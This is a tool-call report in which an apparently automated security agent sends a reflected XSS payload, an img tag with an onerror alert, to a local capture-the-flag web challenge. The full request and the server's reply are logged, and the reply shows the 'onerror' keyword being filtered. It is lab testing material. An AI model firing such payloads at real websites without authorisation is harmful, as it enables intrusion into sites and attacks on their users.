# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Identifier**: verify_img_onerror_payload_ref
- **Call ID**: 3ETOcog330OObCZ5urU7Ur2tQZq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name="><img src=x onerror=alert('XSS')>
redirect-times: 3
regexp-match: (?i)(onerror|alert|TypeError|unconfigurable|flag\{|CTF|can't use)
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32828/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32828/page)
[info] request packet (234 bytes):
GET /page?name=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32828
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32828 is open
[info] dns: 287ns, connect: 233.636µs, server: 3.557493ms, total: 4.753638ms
[info] response: HTTP/1.0 200 OK (body size: 816)
[info] request packet [size:234] saved to /home/djx/yakit-projects/temp/http-request-3066001550.txt
[info] response packet [size:971] saved to /home/djx/yakit-projects/temp/http-response-3026430177.txt
[info] response packet (971 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 03:46:14 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'onerror'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] searching regexp pattern: (?i)(onerror|alert|TypeError|unconfigurable|flag\{|CTF|can't use)
[info] regexp match:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onerror'</div>
                                                                 ^~~~~~~~~~               
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>

[info] regexp match:
  18 |             <div class="box">
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 >                     <div class="solution-text">Sorry you can't use: 'onerror'</div>
                                                                             ^~~~~~~~     
  22 |                     
  23 |                     <input type=text name=name placeholder="Enter your name..." >>
  24 |                 </form>

``````````

## STDERR

(empty)
